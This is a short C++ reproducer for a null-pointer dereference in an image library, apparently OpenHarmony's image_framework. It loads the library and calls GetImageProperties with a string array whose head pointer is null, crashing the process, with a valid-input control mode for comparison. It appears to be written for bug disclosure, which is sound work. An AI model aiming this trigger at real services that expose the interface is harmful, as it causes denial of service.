/* Real-library client for image_framework CJ FFI CArrString head null deref.
 *
 * Target: real out/x86_64_virt/multimedia/image_framework/libcj_image_ffi.z.so
 * Functions:
 *   FfiOHOSCreateImageSourceByPath(char *uri, uint32_t *errCode) -> int64_t id
 *   FfiImageImageSourceImplGetImageProperties(int64_t id, CArrString key, char **value)
 *
 * The property functions iterate `for (i = 0; i < key.size; i++) key.head[i]`
 * without checking key.head.  A CArrString{head=nullptr, size=1} supplied directly
 * over the FFI export crashes the calling process.
 *
 *   ./client <libcj_image_ffi.z.so> <tiny.png> control  -> valid key array
 *   ./client <libcj_image_ffi.z.so> <tiny.png> trigger  -> {head=nullptr,size=1}
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CArrString {
    char **head;
    int64_t size;
};

using CreateByPathFn = int64_t (*)(char *, uint32_t *);
using GetPropsFn = uint32_t (*)(int64_t, CArrString, char **);

int main(int argc, char **argv)
{
    if (argc < 4) {
        fprintf(stderr, "usage: %s <lib> <png> <control|trigger>\n", argv[0]);
        return 2;
    }
    const char *libPath = argv[1];
    const char *pngPath = argv[2];
    const bool control = (strcmp(argv[3], "control") == 0);

    void *h = dlopen(libPath, RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto create_by_path = reinterpret_cast<CreateByPathFn>(dlsym(h, "FfiOHOSCreateImageSourceByPath"));
    auto get_props = reinterpret_cast<GetPropsFn>(dlsym(h, "FfiImageImageSourceImplGetImageProperties"));
    if (create_by_path == nullptr || get_props == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    uint32_t errCode = 0;
    char *path = const_cast<char *>(pngPath);
    int64_t id = create_by_path(path, &errCode);
    fprintf(stderr, "[run] FfiOHOSCreateImageSourceByPath -> id=%lld errCode=%u\n",
        static_cast<long long>(id), errCode);
    if (id < 0 || errCode != 0) {
        fprintf(stderr, "[run] image source creation failed\n");
        return 3;
    }

    char *keys[] = { const_cast<char *>("Orientation") };
    CArrString key = { control ? keys : nullptr, 1 };
    char *value = nullptr;
    fprintf(stderr, "[run] %s GetImageProperties head=%p size=%lld\n",
        control ? "control" : "trigger", static_cast<void *>(key.head), static_cast<long long>(key.size));
    fflush(stderr);
    uint32_t ret = get_props(id, key, &value);
    fprintf(stderr, "[run] GetImageProperties returned %u\n", ret);
    fflush(stderr);
    return 0;
}
